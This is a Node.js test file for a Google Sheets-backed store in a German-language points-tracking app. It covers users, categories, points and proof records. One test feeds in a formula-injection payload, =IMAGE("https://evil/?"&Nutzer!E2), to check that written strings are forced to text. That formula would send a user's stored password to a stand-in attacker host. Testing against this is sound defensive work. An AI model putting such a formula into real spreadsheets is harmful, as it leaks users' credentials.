const test = require('node:test');
const assert = require('node:assert/strict');
const { createSheetStore } = require('../backend/sheetStore.js');
const { handleRequest } = require('../backend/logic.js');
const { createFakeSpreadsheet } = require('./fakeSpreadsheet.js');
const { makeDeps } = require('./helpers.js');

function emptySheets() {
  return {
    Nutzer: [['token', 'username', 'hash', 'salt', 'password']],
    Kategorien: [['id', 'name', 'created_by', 'created_at', 'emoji']],
    Punkte: [['id', 'category_id', 'from_user', 'to_user', 'amount', 'reason', 'created_at', 'status', 'decided_by', 'decided_at']],
    Beweise: [['id', 'point_id', 'file_id', 'uploaded_by', 'created_at']],
  };
}

test('reads users by header name', () => {
  const sheets = emptySheets();
  sheets.Nutzer.push(['t1', ' Anna ', 'h', 's', '']);
  const store = createSheetStore(createFakeSpreadsheet(sheets));
  assert.deepEqual(store.getUsers(), [{ username: 'Anna', password: '', salt: 's', hash: 'h', token: 't1' }]);
});

test('updateUser writes the right cells', () => {
  const sheets = emptySheets();
  sheets.Nutzer.push(['', 'Ben', '', '', 'x']);
  sheets.Nutzer.push(['', 'Anna', '', '', 'geheim']);
  const ss = createFakeSpreadsheet(sheets);
  createSheetStore(ss).updateUser('Anna', { password: '', token: 't1' });
  assert.deepEqual(ss.data.Nutzer[2], ['t1', 'Anna', '', '', '']);
  assert.deepEqual(ss.data.Nutzer[1], ['', 'Ben', '', '', 'x']);
});

test('addPoint appends in header order and amount is a number', () => {
  const sheets = emptySheets();
  sheets.Punkte.push(['p0', 'c1', 'Anna', 'Ben', '3', 'alt', '2026-01-01T00:00:00.000Z', '', '', '']);
  const ss = createFakeSpreadsheet(sheets);
  const store = createSheetStore(ss);
  store.addPoint({ id: 'p1', category_id: 'c1', from_user: 'Anna', to_user: 'Ben', amount: -2, reason: 'r', created_at: '2026-12-15T12:00:00.000Z', status: 'offen' });
  assert.deepEqual(ss.data.Punkte[2], ['p1', 'c1', 'Anna', 'Ben', -2, 'r', '2026-12-15T12:00:00.000Z', 'offen', '', '']);
  assert.deepEqual(store.getPoints().map((p) => p.amount), [3, -2]);
});

test('skips empty rows', () => {
  const sheets = emptySheets();
  sheets.Nutzer.push(['', '', '', '', '']);
  sheets.Nutzer.push(['', 'Anna', '', '', 'pw']);
  sheets.Kategorien.push(['', '', '', '']);
  const store = createSheetStore(createFakeSpreadsheet(sheets));
  assert.equal(store.getUsers().length, 1);
  assert.equal(store.getCategories().length, 0);
});

test('Date cells become ISO strings and numbers become strings', () => {
  const sheets = emptySheets();
  sheets.Kategorien.push([42, 'Bier', 'Anna', new Date('2026-12-15T12:00:00.000Z')]);
  sheets.Nutzer.push(['', 'Anna', '', '', 1234]);
  const store = createSheetStore(createFakeSpreadsheet(sheets));
  assert.deepEqual(store.getCategories(), [{ id: '42', name: 'Bier', created_by: 'Anna', created_at: '2026-12-15T12:00:00.000Z', emoji: '' }]);
  assert.equal(store.getUsers()[0].password, '1234');
});

test('missing sheet throws a clear error', () => {
  const store = createSheetStore(createFakeSpreadsheet({}));
  assert.throws(() => store.getUsers(), /Nutzer/);
});

test('non-empty strings are written as forced text (no formulas, no auto-conversion)', () => {
  const sheets = emptySheets();
  sheets.Nutzer.push(['', 'Anna', '', '', 'x']);
  const ss = createFakeSpreadsheet(sheets);
  const store = createSheetStore(ss);
  store.addPoint({ id: 'p1', category_id: 'c1', from_user: 'Anna', to_user: 'Ben', amount: -2, reason: '=IMAGE("https://evil/?"&Nutzer!E2)', created_at: '2026-12-15T12:00:00.000Z' });
  store.addCategory({ id: 'c2', name: '1/2', created_by: 'Anna', created_at: '2026-12-15T12:00:00.000Z' });
  store.updateUser('Anna', { token: '+tok', password: '' });
  const strings = ss.writes.filter((v) => typeof v === 'string' && v !== '');
  assert.ok(strings.length > 0);
  assert.ok(strings.every((v) => v.startsWith("'")), JSON.stringify(strings));
  assert.ok(ss.writes.includes(-2), 'numbers stay numbers');
  assert.ok(ss.writes.includes(''), 'empty strings are not prefixed');
  // Gelesen wird der Originaltext.
  assert.equal(store.getPoints()[0].reason, '=IMAGE("https://evil/?"&Nutzer!E2)');
  assert.equal(store.getCategories()[0].name, '1/2');
  assert.equal(store.getUsers()[0].token, '+tok');
});

test('end to end via handleRequest', () => {
  const sheets = emptySheets();
  sheets.Nutzer.push(['', 'Anna', '', '', 'geheim']);
  const ss = createFakeSpreadsheet(sheets);
  const store = createSheetStore(ss);
  const deps = makeDeps();
  const login = handleRequest({ action: 'login', username: 'anna', password: 'geheim' }, store, deps);
  assert.equal(login.ok, true);
  assert.equal(ss.data.Nutzer[1][4], '');
  assert.equal(ss.data.Nutzer[1][0], login.data.token);
  const cat = handleRequest({ action: 'createCategory', token: login.data.token, name: 'Bier' }, store, deps);
  assert.equal(cat.ok, true);
  assert.deepEqual(ss.data.Kategorien[1], [cat.data.id, 'Bier', 'Anna', '2026-12-15T12:00:00.000Z', '']);
  const again = handleRequest({ action: 'login', username: 'Anna', password: 'geheim' }, store, deps);
  assert.equal(again.data.token, login.data.token);
});

test('updatePoint writes only the given fields of the right row', () => {
  const sheets = emptySheets();
  sheets.Punkte.push(['p0', 'c1', 'Anna', 'Ben', '3', '', 't0', '', '', '']);
  sheets.Punkte.push(['p1', 'c1', 'Anna', 'Ben', '1', '', 't1', 'offen', '', '']);
  const ss = createFakeSpreadsheet(sheets);
  createSheetStore(ss).updatePoint('p1', { status: 'bestätigt', decided_by: 'Carla', decided_at: 't2' });
  assert.deepEqual(ss.data.Punkte[2], ['p1', 'c1', 'Anna', 'Ben', '1', '', 't1', 'bestätigt', 'Carla', 't2']);
  assert.deepEqual(ss.data.Punkte[1], ['p0', 'c1', 'Anna', 'Ben', '3', '', 't0', '', '', '']);
});

test('points sheet without status column throws a clear error (would otherwise count open points)', () => {
  const sheets = emptySheets();
  sheets.Punkte = [['id', 'category_id', 'from_user', 'to_user', 'amount', 'reason', 'created_at']];
  const store = createSheetStore(createFakeSpreadsheet(sheets));
  assert.throws(() => store.getPoints(), /status.*setupSheets/s);
});

test('addProof appends a Beweise row in header order and getProofs reads it back', () => {
  const sheets = emptySheets();
  sheets.Beweise = [['created_at', 'id', 'point_id', 'uploaded_by', 'file_id']];
  const ss = createFakeSpreadsheet(sheets);
  const store = createSheetStore(ss);
  const proof = { id: 'b1', point_id: 'p1', file_id: 'f1', uploaded_by: 'Carla', created_at: 't1' };
  store.addProof(proof);
  assert.deepEqual(ss.data.Beweise[1], ['t1', 'b1', 'p1', 'Carla', 'f1']);
  assert.deepEqual(store.getProofs(), [proof]);
});

test('deleteProof removes only the matching row', () => {
  const sheets = emptySheets();
  sheets.Beweise.push(['b1', 'p1', 'f1', 'Anna', 't1'], ['b2', 'p1', 'f2', 'Ben', 't2']);
  const ss = createFakeSpreadsheet(sheets);
  const store = createSheetStore(ss);
  store.deleteProof('unknown');
  assert.equal(store.getProofs().length, 2);
  store.deleteProof('b1');
  assert.deepEqual(store.getProofs().map((p) => p.id), ['b2']);
});

test('memoryStore proofs: add, list, delete', () => {
  const { createMemoryStore } = require('../backend/memoryStore.js');
  const store = createMemoryStore();
  store.addProof({ id: 'b1', point_id: 'p1', file_id: 'f1', uploaded_by: 'Anna', created_at: 't1' });
  store.addProof({ id: 'b2', point_id: 'p1', file_id: 'f2', uploaded_by: 'Ben', created_at: 't2' });
  store.deleteProof('b1');
  assert.deepEqual(store.getProofs(), [{ id: 'b2', point_id: 'p1', file_id: 'f2', uploaded_by: 'Ben', created_at: 't2' }]);
});
